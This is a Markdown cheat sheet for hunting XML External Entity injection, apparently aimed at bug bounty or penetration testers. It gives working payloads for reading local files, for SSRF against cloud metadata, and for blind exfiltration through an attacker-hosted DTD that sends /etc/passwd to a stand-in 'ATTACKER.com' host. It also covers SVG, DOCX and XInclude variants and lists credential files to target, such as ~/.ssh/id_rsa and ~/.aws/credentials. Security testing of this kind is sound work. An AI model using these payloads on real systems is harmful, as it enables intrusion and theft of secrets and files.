# Hunt: XML External Entity (XXE) Injection

## What Is XXE

XXE occurs when an XML parser processes external entity references. Find it wherever XML is accepted.

## Entry Points

- File uploads (DOCX, XLSX, SVG, XML files)
- API requests with `Content-Type: application/xml` or `text/xml`
- SOAP web services
- REST endpoints that accept XML
- RSS/Atom feed parsers
- GraphQL with XML input
- PDF generators (via SVG/XML)
- WebDAV

## Basic XXE Payloads

### File Read (Linux)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><user>&xxe;</user></root>
```

### File Read (Windows)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]>
<root><user>&xxe;</user></root>
```

### SSRF via XXE
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<root><user>&xxe;</user></root>
```

### Blind XXE (OOB via DTD)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://ATTACKER.com/evil.dtd">
  %xxe;
]>
<root><user>test</user></root>
```

**evil.dtd (hosted on attacker server):**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER.com/?x=%file;'>">
%eval;
%exfil;
```

## SVG XXE (Common in Image Upload)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```
Upload as `.svg` where images are processed server-side.

## DOCX/XLSX XXE

DOCX and XLSX files are ZIP archives containing XML. Inject into `word/document.xml` or `xl/workbook.xml`:

```bash
# Unzip
mkdir docx_exploit && cp target.docx docx_exploit/
cd docx_exploit && unzip *.docx

# Edit word/document.xml — add DTD after XML declaration
# Rezip
zip -r exploit.docx .
```

## XInclude (When You Can't Control DOCTYPE)

When the app wraps your XML in a larger document:
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

## Content-Type Switching

If the endpoint accepts JSON, try switching to XML:
```
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><key>&xxe;</key></root>
```

## Error-Based XXE (Get File Content in Error)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
```

## Common Targets for XXE File Read

```
/etc/passwd
/etc/shadow
/etc/hostname
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/var/www/html/config.php
/var/www/html/.env
~/.ssh/id_rsa
~/.aws/credentials
/app/config/database.yml
/opt/app/config.json
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Local file read (/etc/passwd) | High |
| Local file read (source code, config, secrets) | Critical |
| SSRF via XXE (internal network access) | High-Critical |
| Cloud metadata via XXE | Critical |
| Blind OOB XXE confirmed | High |
| DoS via recursive entities (Billion Laughs) | Medium |
